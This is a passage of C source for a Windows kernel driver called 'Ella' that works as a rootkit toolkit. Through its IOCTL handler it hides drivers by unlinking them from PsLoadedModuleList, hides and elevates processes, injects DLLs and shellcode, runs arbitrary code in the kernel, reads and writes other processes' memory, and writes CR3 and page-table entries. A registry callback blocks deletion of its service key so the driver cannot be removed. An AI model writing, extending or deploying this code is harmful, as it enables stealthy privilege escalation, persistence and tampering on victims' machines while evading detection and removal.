                            if (copyLen > (sizeof(res->ModuleName) - sizeof(WCHAR)))
                                copyLen = sizeof(res->ModuleName) - sizeof(WCHAR);
                            RtlCopyMemory(res->ModuleName, entry->BaseDllName.Buffer, copyLen);
                            res->ModuleName[copyLen / sizeof(WCHAR)] = L'\0';
                        }
                        res->Status = STATUS_SUCCESS;
                        break;
                    }
                    entry = (PLDR_DATA_TABLE_ENTRY_X)entry->InLoadOrderLinks.Flink;
                }
            }
            __except (EXCEPTION_EXECUTE_HANDLER) { res->Status = STATUS_ACCESS_VIOLATION; }

            if (locked) { ExReleaseResourceLite(pRes); KeLeaveCriticalRegion(); }

            info = sizeof(MOD_RES); status = STATUS_SUCCESS;
            goto done;
        }

        {
            PEPROCESS process = NULL;
            if (NT_SUCCESS(PsLookupProcessByProcessId(localReq.Pid, &process))) {
                PPEB peb = PsGetProcessPeb(process);
                if (peb) {
                    KAPC_STATE apc;
                    KeStackAttachProcess(process, &apc);
                    __try {
                        PPEB_LDR_DATA ldr = peb->Ldr;
                        if (ldr) {
                            PLIST_ENTRY head = &ldr->InLoadOrderModuleList;
                            for (PLIST_ENTRY it = head->Flink; it != head; it = it->Flink) {
                                PLDR_DATA_TABLE_ENTRY_X entry =
                                    CONTAINING_RECORD(it, LDR_DATA_TABLE_ENTRY_X, InLoadOrderLinks);
                                ULONG_PTR base = (ULONG_PTR)entry->DllBase;
                                if (localReq.Address >= base &&
                                    localReq.Address < base + entry->SizeOfImage) {
                                    res->Found = TRUE;
                                    res->ModuleBase = base;
                                    res->ModuleSize = entry->SizeOfImage;
                                    if (entry->BaseDllName.Buffer &&
                                        entry->BaseDllName.Length > 0) {
                                        ULONG copyLen = entry->BaseDllName.Length;
                                        if (copyLen > (sizeof(res->ModuleName) - sizeof(WCHAR)))
                                            copyLen = sizeof(res->ModuleName) - sizeof(WCHAR);
                                        RtlCopyMemory(res->ModuleName,
                                            entry->BaseDllName.Buffer, copyLen);
                                        res->ModuleName[copyLen / sizeof(WCHAR)] = L'\0';
                                    }
                                    res->Status = STATUS_SUCCESS;
                                    break;
                                }
                            }
                        }
                    }
                    __except (EXCEPTION_EXECUTE_HANDLER) {
                        res->Status = STATUS_ACCESS_VIOLATION;
                    }
                    KeUnstackDetachProcess(&apc);
                }
                ObDereferenceObject(process);
            }
        }

        info = sizeof(MOD_RES); status = STATUS_SUCCESS;
        goto done;
    }


    if (code == IOCTL_GET_VAD_MAP) {
        if (inLen < sizeof(HANDLE)) {
            DbgPrint("[Ella] VAD_MAP: buffer too small\n");
            status = STATUS_BUFFER_TOO_SMALL;
            goto done;
        }

        HANDLE pid = *(HANDLE*)Irp->AssociatedIrp.SystemBuffer;
        DbgPrint("[Ella] VAD_MAP: pid=%p outLen=%lu\n", pid, outLen);

        PEPROCESS process = NULL;
        if (!NT_SUCCESS(PsLookupProcessByProcessId(pid, &process))) {
            DbgPrint("[Ella] VAD_MAP: lookup failed for pid=%p\n", pid);
            status = STATUS_INVALID_PARAMETER;
            goto done;
        }

#define MAX_VAD_ENTRIES 1024
        ULONG maxSize = sizeof(VAD_MAP_RES) + sizeof(VAD_ENTRY) * MAX_VAD_ENTRIES;
        PVAD_MAP_RES res = (PVAD_MAP_RES)ExAllocatePoolWithTag(NonPagedPool, maxSize, 'VadM');
        if (!res) {
            DbgPrint("[Ella] VAD_MAP: alloc failed\n");
            ObDereferenceObject(process);
            status = STATUS_INSUFFICIENT_RESOURCES;
            goto done;
        }
        RtlZeroMemory(res, maxSize);

        /* Open a real process handle for ZwQueryVirtualMemory */
        HANDLE hProc = NULL;
        NTSTATUS ost = ObOpenObjectByPointer(process, OBJ_KERNEL_HANDLE, NULL,
            PROCESS_QUERY_INFORMATION, *PsProcessType, KernelMode, &hProc);
        if (!NT_SUCCESS(ost)) {
            DbgPrint("[Ella] VAD_MAP: ObOpenObjectByPointer failed 0x%X\n", ost);
            ExFreePoolWithTag(res, 'VadM');
            ObDereferenceObject(process);
            status = ost;
            goto done;
        }

        /* Enter the target address space so g_PteBase maps its page tables */
        KAPC_STATE apc;
        KeStackAttachProcess(process, &apc);

        ULONG_PTR addr = 0;
        MEMORY_BASIC_INFORMATION mbi;
        SIZE_T retLen = 0;

        __try {
            while (NT_SUCCESS(ZwQueryVirtualMemory(hProc, (PVOID)addr,
                MemoryBasicInformation, &mbi,
                sizeof(mbi), &retLen)))
            {
                if (res->Count >= MAX_VAD_ENTRIES) {
                    DbgPrint("[Ella] VAD_MAP: truncating at %lu entries\n", MAX_VAD_ENTRIES);
                    break;
                }

                if (mbi.State == MEM_COMMIT) {
                    VAD_ENTRY* e = &res->Entries[res->Count];
                    e->BaseAddress = (ULONG_PTR)mbi.BaseAddress;
                    e->Size = mbi.RegionSize;
                    e->Protection = mbi.Protect;

                    /* Read the PTE via the self-map of the attached process */
                    ULONG_PTR pte_va = g_PteBase +
                        ((e->BaseAddress >> 9) & 0x7FFFFFFFF8ULL);

                    __try {
                        UINT64 pte_val = *(volatile UINT64*)pte_va;
                        e->Present = (pte_val & 1) != 0;
                        e->Writable = (pte_val & 2) != 0;
                        e->User = (pte_val & 4) != 0;
                        e->Executable = (pte_val & (1ULL << 63)) == 0;
                    }
                    __except (EXCEPTION_EXECUTE_HANDLER) {
                        e->Present = FALSE;
                        DbgPrint("[Ella] PTE fault va=0x%llX pte=0x%llX\n",
                            (UINT64)e->BaseAddress, (UINT64)pte_va);
                    }

                    res->Count++;
                }

                ULONG_PTR next = (ULONG_PTR)mbi.BaseAddress + mbi.RegionSize;
                if (mbi.RegionSize == 0 || next <= addr) break;
                addr = next;
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            DbgPrint("[Ella] VAD_MAP: fault during VAD enumeration\n");
        }

        KeUnstackDetachProcess(&apc);

        ZwClose(hProc);
        ObDereferenceObject(process);
        DbgPrint("[Ella] VAD_MAP: collected %lu entries\n", res->Count);

        ULONG outSize = sizeof(VAD_MAP_RES) + sizeof(VAD_ENTRY) * res->Count;
        if (outLen < outSize) {
            DbgPrint("[Ella] VAD_MAP: outLen=%lu needed=%lu\n", outLen, outSize);
            status = STATUS_BUFFER_TOO_SMALL;
            res->Count = (outLen >= sizeof(VAD_MAP_RES))
                ? (outLen - sizeof(VAD_MAP_RES)) / sizeof(VAD_ENTRY) : 0;
            outSize = sizeof(VAD_MAP_RES);
        }
        else {
            status = STATUS_SUCCESS;
        }

        RtlCopyMemory(Irp->AssociatedIrp.SystemBuffer, res, outSize);
        info = outSize;
        ExFreePoolWithTag(res, 'VadM');
        goto done;
    }

    if (code == IOCTL_PTE_AUTO_MODE) {
        if (inLen < sizeof(AUTO_MODE_REQ) || outLen < sizeof(AUTO_MODE_RES)) {
            status = STATUS_BUFFER_TOO_SMALL;
            goto done;
        }

        AUTO_MODE_REQ* req = (AUTO_MODE_REQ*)Irp->AssociatedIrp.SystemBuffer;
        AUTO_MODE_RES* res = (AUTO_MODE_RES*)Irp->AssociatedIrp.SystemBuffer;
        RtlZeroMemory(res, sizeof(AUTO_MODE_RES));

        DbgPrint("[Ella] AUTO: VA=0x%llX PID=%p\n", (UINT64)req->VirtualAddress, req->Pid);

        // --- Step 1: WalkPTE ---
        res->Status = WalkPTE(req->Pid, req->VirtualAddress,
            &res->PteAddress, &res->PteValue,
            &res->PhysicalAddress, &res->IsLargePage);

        if (!NT_SUCCESS(res->Status)) {
            DbgPrint("[Ella] AUTO: WalkPTE FAILED 0x%08X\n", res->Status);
            info = sizeof(AUTO_MODE_RES);
            goto done;
        }

        DbgPrint("[Ella] AUTO: WalkPTE OK. PTE=0x%llX Val=0x%llX PA=0x%llX\n",
            (UINT64)res->PteAddress, res->PteValue, res->PhysicalAddress);

        // --- Step 2: Physical Write Test ---
        if (res->PhysicalAddress != 0 && !res->IsLargePage) {
            PHYSICAL_ADDRESS page_pa = { .QuadPart = res->PhysicalAddress & ~0xFFFULL };
            PVOID mapped = MmMapIoSpaceEx(page_pa, PAGE_SIZE, PAGE_READWRITE | PAGE_NOCACHE);

            if (mapped) {
                PUCHAR page = (PUCHAR)mapped;
                UINT32 offset = res->PhysicalAddress & 0xFFF;
                UCHAR old_byte = page[offset];

                // Write the same byte back as a test
                page[offset] = old_byte;

                res->PhysWriteStatus = STATUS_SUCCESS;
                res->PhysWriteSuccess = TRUE;
                DbgPrint("[Ella] AUTO: PHYS WRITE OK at PA 0x%llX\n", res->PhysicalAddress);

                MmUnmapIoSpace(mapped, PAGE_SIZE);
            }
            else {
                res->PhysWriteStatus = STATUS_INSUFFICIENT_RESOURCES;
                res->PhysWriteSuccess = FALSE;
                DbgPrint("[Ella] AUTO: PHYS MAP FAILED for PA 0x%llX\n", page_pa.QuadPart);
            }
        }
        else {
            res->PhysWriteStatus = STATUS_NOT_SUPPORTED;
        }

        // --- Step 3: Virtual PTE Write Test ---
        if (res->PteAddress && res->PteAddress >= 0xFFFF800000000000ULL) {
            PEPROCESS process = NULL;
            if (NT_SUCCESS(PsLookupProcessByProcessId(req->Pid, &process))) {
                ULONG_PTR cr3 = *(ULONG_PTR*)((PUCHAR)process + 0x28);
                KAPC_STATE apc;

                KeStackAttachProcess(process, &apc);
                ULONG_PTR saved_cr3 = __readcr3();
                __writecr3(cr3 & 0x000FFFFFFFFFF000ULL);

                __try {
                    // Write the PTE value back to itself
                    *(volatile UINT64*)res->PteAddress = res->PteValue;
                    res->VirtWriteStatus = STATUS_SUCCESS;
                    res->VirtWriteSuccess = TRUE;
                    DbgPrint("[Ella] AUTO: VIRT WRITE OK at 0x%llX\n", (UINT64)res->PteAddress);
                }
                __except (EXCEPTION_EXECUTE_HANDLER) {
                    res->VirtWriteStatus = STATUS_ACCESS_VIOLATION;
                    res->VirtWriteSuccess = FALSE;
                    DbgPrint("[Ella] AUTO: VIRT WRITE FAULTED\n");
                }

                __writecr3(saved_cr3);
                KeUnstackDetachProcess(&apc);
                ObDereferenceObject(process);
            }
            else {
                res->VirtWriteStatus = STATUS_INVALID_PARAMETER;
            }
        }
        else {
            res->VirtWriteStatus = STATUS_NOT_SUPPORTED;
        }

        info = sizeof(AUTO_MODE_RES);
        status = STATUS_SUCCESS;
        goto done;
    }


    if (code == IOCTL_HIDE_DRIVER) {
        if (inLen < sizeof(HIDE_DRV_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        HIDE_DRV_REQ* req = (HIDE_DRV_REQ*)Irp->AssociatedIrp.SystemBuffer;

        req->DriverName[127] = L'\0';

        /* Case 1: hiding ourselves — use the cached base + idempotent path */
        if (WideStrEqualCI(req->DriverName, L"Ella.sys") ||
            WideStrEqualCI(req->DriverName, L"betaElla.sys")) {

            status = HideDriverFromModuleListEx(g_DriverBase, req->ForceUnsafe);

            if (status == STATUS_ELLA_LOCK_UNAVAILABLE) {
                ELLA_LOG("[Ella] IOCTL_HIDE_DRIVER '%ws': lock unavailable, "
                    "client may retry with ForceUnsafe=1\n", req->DriverName);
            }
            else if (status == STATUS_ELLA_ALREADY_HIDDEN) {
                ELLA_LOG("[Ella] IOCTL_HIDE_DRIVER '%ws': already hidden\n", req->DriverName);
                status = STATUS_SUCCESS;
            }
            else {
                ELLA_LOG("[Ella] IOCTL_HIDE_DRIVER '%ws' -> 0x%08X\n", req->DriverName, status);
            }
            goto done;
        }

        /* Case 2: hiding some other driver by name — locked traversal */
        {
            /* Case 2: hiding some other driver by name — locked traversal */
            {
                PERESOURCE pRes = ResolvePsLoadedModuleResource();
                if (!pRes && !req->ForceUnsafe) {
                    status = STATUS_ELLA_LOCK_UNAVAILABLE;
                    ELLA_LOG("[Ella] IOCTL_HIDE_DRIVER '%ws': lock unavailable\n", req->DriverName);
                    goto done;
                }

                BOOLEAN found = FALSE;
                BOOLEAN locked = FALSE;

                __try {
                    if (pRes) {
                        KeEnterCriticalRegion();
                        ExAcquireResourceExclusiveLite(pRes, TRUE);
                        locked = TRUE;
                    }
                    else {
                        ELLA_LOG("[Ella] WARNING: forcing unlink of '%ws' without lock\n", req->DriverName);
                    }

                    PLDR_DATA_TABLE_ENTRY_X entry =
                        (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList->Flink;

                    while (entry != (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList) {
                        PLDR_DATA_TABLE_ENTRY_X next =
                            (PLDR_DATA_TABLE_ENTRY_X)entry->InLoadOrderLinks.Flink;

                        if (entry->BaseDllName.Buffer &&
                            WideStrEqualCI(entry->BaseDllName.Buffer, req->DriverName)) {

                            if (entry->InLoadOrderLinks.Flink && entry->InLoadOrderLinks.Blink)
                                RemoveEntryList(&entry->InLoadOrderLinks);
                            if (entry->InMemoryOrderLinks.Flink && entry->InMemoryOrderLinks.Blink)
                                RemoveEntryList(&entry->InMemoryOrderLinks);
                            if (entry->InInitializationOrderLinks.Flink && entry->InInitializationOrderLinks.Blink)
                                RemoveEntryList(&entry->InInitializationOrderLinks);

                            entry->InLoadOrderLinks.Flink = NULL;
                            entry->InLoadOrderLinks.Blink = NULL;
                            entry->InMemoryOrderLinks.Flink = NULL;
                            entry->InMemoryOrderLinks.Blink = NULL;
                            entry->InInitializationOrderLinks.Flink = NULL;
                            entry->InInitializationOrderLinks.Blink = NULL;
                            found = TRUE;
                            break;
                        }
                        entry = next;
                    }
                }
                __except (EXCEPTION_EXECUTE_HANDLER) { found = FALSE; }

                if (locked) {
                    ExReleaseResourceLite(pRes);
                    KeLeaveCriticalRegion();
                }

                status = found ? STATUS_SUCCESS : STATUS_NOT_FOUND;
                ELLA_LOG("[Ella] IOCTL_HIDE_DRIVER '%ws' -> 0x%08X\n", req->DriverName, status);
                goto done;
            }
        }
    }



    if (code == IOCTL_MEM_READ) {
        if (MemReqLooksSane((PMEM_REQ)Irp->AssociatedIrp.SystemBuffer,
            inLen, outLen, FALSE)) {
            PMEM_REQ r = (PMEM_REQ)Irp->AssociatedIrp.SystemBuffer;
            ULONG copied = 0;
            status = MemRead(r->Pid, r->Address,
                (PUCHAR)Irp->AssociatedIrp.SystemBuffer + sizeof(MEM_REQ),
                r->Size, &copied);
            if (NT_SUCCESS(status)) info = sizeof(MEM_REQ) + copied;
        }
        else status = STATUS_INVALID_PARAMETER;
        goto done;
    }
    if (code == IOCTL_MEM_WRITE) {
        if (MemReqLooksSane((PMEM_REQ)Irp->AssociatedIrp.SystemBuffer,
            inLen, outLen, TRUE)) {
            PMEM_REQ r = (PMEM_REQ)Irp->AssociatedIrp.SystemBuffer;
            ULONG copied = 0;
            status = MemWrite(r->Pid, r->Address,
                (PUCHAR)Irp->AssociatedIrp.SystemBuffer + sizeof(MEM_REQ),
                r->Size, &copied);
            if (NT_SUCCESS(status) && copied < r->Size) status = STATUS_PARTIAL_COPY;
            if (NT_SUCCESS(status)) info = 0;
        }
        else status = STATUS_INVALID_PARAMETER;
        goto done;
    }


    if (code == IOCTL_PROC_LIST) {
        ULONG maxEntries = (outLen > sizeof(ULONG) * 2)
            ? (outLen - sizeof(ULONG) * 2) / sizeof(PROC_ENTRY) : 0;
        if (maxEntries == 0) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PPROC_LIST_HDR hdr = (PPROC_LIST_HDR)Irp->AssociatedIrp.SystemBuffer;
        status = BuildProcessList(hdr, maxEntries);
        if (NT_SUCCESS(status)) {
            info = sizeof(ULONG) * 2 + hdr->Count * sizeof(PROC_ENTRY);
        }
        goto done;
    }
    if (code == IOCTL_SET_PROCESS_MASK) {
        if (inLen >= sizeof(ACCESS_MASK)) {
            g_ProcessStripMask = *(ACCESS_MASK*)Irp->AssociatedIrp.SystemBuffer;
            status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_GET_PROCESS_FLAGS) {
        if (outLen >= sizeof(ULONG) && inLen >= sizeof(PROC_REQ)) {
            PPROC_REQ r = (PPROC_REQ)Irp->AssociatedIrp.SystemBuffer;
            *(ULONG*)Irp->AssociatedIrp.SystemBuffer = GetProcessFlagsInternal(r->Pid);
            info = sizeof(ULONG);
            status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_DUMP_REGIONS) {
        if (inLen >= sizeof(DUMP_REQ)) {
            PDUMP_REQ r = (PDUMP_REQ)Irp->AssociatedIrp.SystemBuffer;
            if (r->RegionCount > 0x10000) { status = STATUS_INVALID_PARAMETER; goto done; }
            ULONG need = sizeof(DUMP_REQ) + r->RegionCount * sizeof(REGION_RANGE);
            if (need < sizeof(DUMP_REQ)) { status = STATUS_INVALID_PARAMETER; goto done; }
            if (inLen >= need)
                status = DumpProcess(r->Pid, r->OutPath, (PREGION_RANGE)((PUCHAR)r + sizeof(DUMP_REQ)), r->RegionCount);
            else status = STATUS_BUFFER_TOO_SMALL;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_INJECT_KERNEL) {
        if (inLen < sizeof(INJECT_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        INJECT_REQ* req = (INJECT_REQ*)Irp->AssociatedIrp.SystemBuffer;

        BOOLEAN loaded = FALSE;
        status = InjectDllKernel(req->Pid, req->DllPath, &loaded);

        // Return the boolean to the client
        if (outLen >= sizeof(BOOLEAN)) {
            *(BOOLEAN*)Irp->AssociatedIrp.SystemBuffer = loaded;
            info = sizeof(BOOLEAN);
        }
        goto done;
    }
    if (code == IOCTL_INJECT_SHELLCODE) {
        if (inLen >= sizeof(SHELLCODE_REQ)) {
            PSHELLCODE_REQ r = (PSHELLCODE_REQ)Irp->AssociatedIrp.SystemBuffer;
            if (r->CodeLen != 0 && r->CodeLen <= inLen - sizeof(SHELLCODE_REQ)) {
                PVOID shell = (PUCHAR)Irp->AssociatedIrp.SystemBuffer + sizeof(SHELLCODE_REQ);
                status = InjectShellcodeKernel(r->Pid, shell, r->CodeLen);
            }
            else status = STATUS_INVALID_PARAMETER;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_KERNEL_EXEC) {
        if (inLen >= sizeof(KEXEC_REQ)) {
            PKEXEC_REQ r = (PKEXEC_REQ)Irp->AssociatedIrp.SystemBuffer;
            if (r->CodeLen != 0 && r->CodeLen <= inLen - sizeof(KEXEC_REQ)) {
                PVOID kcode = (PUCHAR)Irp->AssociatedIrp.SystemBuffer + sizeof(KEXEC_REQ);
                status = KernelExec(kcode, r->CodeLen, r->Pid);
            }
            else status = STATUS_INVALID_PARAMETER;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_SET_BOOT_CONFIG) {
        if (inLen >= sizeof(BOOT_CONFIG)) {
            PBOOT_CONFIG c = (PBOOT_CONFIG)Irp->AssociatedIrp.SystemBuffer;
            if (c->Count > MAX_BOOT_ENTRIES) { status = STATUS_INVALID_PARAMETER; goto done; }
            KIRQL i;
            KeAcquireSpinLock(&g_BootConfigLock, &i);
            RtlCopyMemory(&g_BootConfig, c, sizeof(BOOT_CONFIG));
            KeReleaseSpinLock(&g_BootConfigLock, i);
            ResetBootAppliedFlags();
            BeginInternalRegOp();
            SaveBootConfigToRegistryKernel(c);
            SaveBootConfigToDiskKernel(c);
            EndInternalRegOp();
            ApplyBootConfigPass();
            status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_GET_BOOT_CONFIG) {
        if (outLen >= sizeof(BOOT_CONFIG)) {
            KIRQL i;
            KeAcquireSpinLock(&g_BootConfigLock, &i);
            RtlCopyMemory(Irp->AssociatedIrp.SystemBuffer, &g_BootConfig, sizeof(BOOT_CONFIG));
            KeReleaseSpinLock(&g_BootConfigLock, i);
            info = sizeof(BOOT_CONFIG);
            status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_APPLY_BOOT_CONFIG) {
        ResetBootAppliedFlags();
        ApplyBootConfigPass();
        status = STATUS_SUCCESS;
        goto done;
    }
    if (code == IOCTL_RESET_BOOT_CONFIG) {
        BOOT_CONFIG d = { 0 };
        d.Count = g_PresetCount > MAX_BOOT_ENTRIES ? MAX_BOOT_ENTRIES : g_PresetCount;
        for (ULONG i = 0; i < d.Count; i++) d.Entries[i] = g_PresetEntries[i];
        d.UserModified = FALSE;
        KIRQL i;
        KeAcquireSpinLock(&g_BootConfigLock, &i);
        RtlCopyMemory(&g_BootConfig, &d, sizeof(BOOT_CONFIG));
        KeReleaseSpinLock(&g_BootConfigLock, i);
        ResetBootAppliedFlags();
        BeginInternalRegOp();
        SaveBootConfigToRegistryKernel(&d);
        SaveBootConfigToDiskKernel(&d);
        EndInternalRegOp();
        ApplyBootConfigPass();
        status = STATUS_SUCCESS;
        goto done;
    }
    if (code == IOCTL_SET_DENY_PATH) {
        if (inLen >= sizeof(DENY_REQ)) {
            PDENY_REQ r = (PDENY_REQ)Irp->AssociatedIrp.SystemBuffer;
            if (r->Path[0] != L'\\' || wcsstr(r->Path, L"..")) {
                status = STATUS_INVALID_PARAMETER; goto done;
            }
            KIRQL irql;
            KeAcquireSpinLock(&g_DeniedLock, &irql);
            if (r->Action == 0) {
                for (ULONG i = 0; i < g_DeniedCount; i++)
                    if (g_DeniedPaths[i].Active &&
                        WideStrEqualCI(g_DeniedPaths[i].Suffix, r->Path)) {
                        g_DeniedPaths[i].Active = FALSE;
                        if (i == g_DeniedCount - 1) g_DeniedCount--;
                        break;
                    }
            }
            else {
                if (g_DeniedCount < ELLA_MAX_DENIED) {
                    RtlStringCchCopyW(g_DeniedPaths[g_DeniedCount].Suffix,
                        DENY_NAME_LEN, r->Path);
                    g_DeniedPaths[g_DeniedCount].Active = TRUE;
                    g_DeniedCount++;
                }
                else status = STATUS_QUOTA_EXCEEDED;
            }
            KeReleaseSpinLock(&g_DeniedLock, irql);
            if (status != STATUS_QUOTA_EXCEEDED) status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }

    if (code == IOCTL_CLEAR_DENY) {
        KIRQL irql;
        KeAcquireSpinLock(&g_DeniedLock, &irql);
        g_DeniedCount = 0;
        KeReleaseSpinLock(&g_DeniedLock, irql);
        status = STATUS_SUCCESS;
        goto done;
    }

    if (inLen >= sizeof(PROC_REQ)) {
        PPROC_REQ r = (PPROC_REQ)Irp->AssociatedIrp.SystemBuffer;
        if (code == IOCTL_SET_PROTECTION)             status = SetProtection(r->Pid, r->Value);
        else if (code == IOCTL_GET_PROTECTION) {
            if (outLen >= sizeof(UCHAR)) {
                UCHAR v = 0;
                status = GetProtection(r->Pid, &v);
                if (NT_SUCCESS(status)) { *(PUCHAR)Irp->AssociatedIrp.SystemBuffer = v; info = sizeof(UCHAR); }
            }
            else status = STATUS_BUFFER_TOO_SMALL;
        }
        else if (code == IOCTL_SET_PROTECTED_PID) { SetProtectedTarget(r->Pid); status = STATUS_SUCCESS; }
        else if (code == IOCTL_HIDE_PROCESS)      status = HideProcessInternal(r->Pid, TRUE);
        else if (code == IOCTL_UNHIDE_PROCESS)    status = HideProcessInternal(r->Pid, FALSE);
        else if (code == IOCTL_ELEVATE_PROCESS)   status = ElevateProcess(r->Pid);
        else if (code == IOCTL_DELEVATE_PROCESS)  status = DeElevateProcess(r->Pid);
        else if (code == IOCTL_SUSPEND_KERNEL)    status = SuspendProcessKernel(r->Pid);
        else if (code == IOCTL_RESUME_KERNEL)     status = ResumeProcessKernel(r->Pid);
        else if (code == IOCTL_KILL_KERNEL)       status = KillProcessKernel(r->Pid);
        else if (code == IOCTL_GET_HYPERVISOR_STATUS) {
            if (outLen < HV_BUF_SIZE || Irp->AssociatedIrp.SystemBuffer == NULL) {
                status = STATUS_BUFFER_TOO_SMALL;
            }
            else {
                PUCHAR buf = (PUCHAR)Irp->AssociatedIrp.SystemBuffer;
                RtlZeroMemory(buf, HV_BUF_SIZE);

                int cpuInfo[4] = { 0 };
                __cpuid(cpuInfo, 1);
                ULONG present = ((cpuInfo[2] & (1u << 31)) != 0) ? 1 : 0;
                RtlCopyMemory(buf, &present, sizeof(present));   /* offset 0..3 */

                if (present) {
                    __cpuid(cpuInfo, 0x40000000);
                    RtlCopyMemory(buf + 4, &cpuInfo[1], 4);      /* offset 4..7   */
                    RtlCopyMemory(buf + 8, &cpuInfo[2], 4);      /* offset 8..11  */
                    RtlCopyMemory(buf + 12, &cpuInfo[3], 4);     /* offset 12..15 */
                    buf[16] = '\0';                              /* offset 16     */
                }
                info = HV_BUF_SIZE;
                status = STATUS_SUCCESS;
            }
        }
    }
done:
    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = info;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}
static NTSTATUS EllaRegistryCallback(
    PVOID CallbackContext,
    PVOID Argument1,
    PVOID Argument2)
{
    UNREFERENCED_PARAMETER(CallbackContext);
    REG_NOTIFY_CLASS op = (REG_NOTIFY_CLASS)(ULONG_PTR)Argument1;

    if (op != RegNtPreDeleteKey && op != RegNtPreDeleteValueKey)
        return STATUS_SUCCESS;

    /* Let PopKernEL.exe -clean through. It runs as SYSTEM but we also
       check the image path so a random SYSTEM process cannot delete it. */
    if (CallerIsPopKernel())
        return STATUS_SUCCESS;

    /* If the key being deleted is Ella's service key, deny it. */
    if (op == RegNtPreDeleteKey) {
        PREG_DELETE_KEY_INFORMATION info = (PREG_DELETE_KEY_INFORMATION)Argument2;
        if (info && info->Object) {

            if (NT_SUCCESS(ObQueryNameString(info->Object, NULL, 0, NULL))) {
                /* Need a buffer; ObQueryNameString needs two calls. */
            }
            /* Simpler: use the cached path and compare the object pointer
               via the callback context, or open the key by name and compare
               handles. In practice, the most reliable check is:
               query the key name from the object. */
            UNICODE_STRING keyName;
            WCHAR buf[512];
            keyName.Buffer = buf;
            keyName.Length = 0;
            keyName.MaximumLength = sizeof(buf);
            ULONG ret = 0;
            if (NT_SUCCESS(ObQueryNameString(info->Object, (POBJECT_NAME_INFORMATION)buf,
                sizeof(buf), &ret))) {
                POBJECT_NAME_INFORMATION oni = (POBJECT_NAME_INFORMATION)buf;
                if (RtlEqualUnicodeString(&oni->Name, &g_EllaServiceKeyPath, TRUE)) {
                    ELLA_LOG("[Ella] RegCallback: denied DeleteKey on Ella service key from PID %p\n",
                        PsGetCurrentProcessId());
                    return STATUS_ACCESS_DENIED;
                }
            }
        }
    }
    return STATUS_SUCCESS;
}




static BOOLEAN HideDriverFromModuleList(PVOID DriverBase) {
    if (g_DriverHidden) return TRUE;          // idempotent: never unlink twice

    PERESOURCE pRes = ResolvePsLoadedModuleResource();  // your runtime resolver
    if (!pRes) return FALSE;

    BOOLEAN found = FALSE;

    KeEnterCriticalRegion();
    ExAcquireResourceExclusiveLite(pRes, TRUE);

    __try {
        PLDR_DATA_TABLE_ENTRY_X entry =
            (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList->Flink;

        while (entry != (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList) {
            // Cache next BEFORE any modification
            PLDR_DATA_TABLE_ENTRY_X next =
                (PLDR_DATA_TABLE_ENTRY_X)entry->InLoadOrderLinks.Flink;

            if (entry->DllBase == DriverBase) {
                if (entry->InLoadOrderLinks.Flink != NULL &&
                    entry->InLoadOrderLinks.Blink != NULL)
                    RemoveEntryList(&entry->InLoadOrderLinks);
                if (entry->InMemoryOrderLinks.Flink != NULL &&
                    entry->InMemoryOrderLinks.Blink != NULL)
                    RemoveEntryList(&entry->InMemoryOrderLinks);
                if (entry->InInitializationOrderLinks.Flink != NULL &&
                    entry->InInitializationOrderLinks.Blink != NULL)
                    RemoveEntryList(&entry->InInitializationOrderLinks);

                entry->InLoadOrderLinks.Flink = NULL;
                entry->InLoadOrderLinks.Blink = NULL;
                entry->InMemoryOrderLinks.Flink = NULL;
                entry->InMemoryOrderLinks.Blink = NULL;
                entry->InInitializationOrderLinks.Flink = NULL;
                entry->InInitializationOrderLinks.Blink = NULL;

                found = TRUE;
                break;
            }
            entry = next;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        found = FALSE;
    }

    ExReleaseResourceLite(pRes);
    KeLeaveCriticalRegion();

    if (found) g_DriverHidden = TRUE;
    return found;
}
// DRIVER ENTRY

static BOOLEAN g_ObCallbacksRegistered = FALSE;

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    KeInitializeSpinLock(&g_SavedTokensLock);
    KeInitializeSpinLock(&g_BootConfigLock);
    KeInitializeSpinLock(&g_ProtectedLock);
    KeInitializeSpinLock(&g_DeniedLock);
    KeInitializeSpinLock(&g_ProtectedIdsLock);
    KeInitializeEvent(&g_ReElevateStop, NotificationEvent, FALSE);
    KeInitializeMutex(&g_LogMutex, 0);
    RtlZeroMemory(&g_BootConfig, sizeof(g_BootConfig));
    KeInitializeSpinLock(&g_NeuteredLock);
    KeInitializeSpinLock(&g_HiddenLock);

    g_DriverBase = DriverObject->DriverStart;

    ELLA_LOG("[Ella] ===== DriverEntry =====\n");

    /* ---- Registry callback ---- */
    {
        /* FIX: pass DriverObject, not g_DeviceObject. */
        NTSTATUS rs = EllaRegisterRegCallback(DriverObject);
        if (!NT_SUCCESS(rs)) {
            /* Already logged in the wrapper. Consider failing closed:
               an Ella whose key is not protected is trivially removable. */
        }
    }

    /* ---- Boot config ---- */
    {
        BOOT_CONFIG cfg = { 0 };
        BOOLEAN loaded = FALSE;
        if (NT_SUCCESS(LoadBootConfigFromDiskKernel(&cfg))) loaded = TRUE;
        if (!loaded) {
            cfg.Count = g_PresetCount > MAX_BOOT_ENTRIES ? MAX_BOOT_ENTRIES : g_PresetCount;
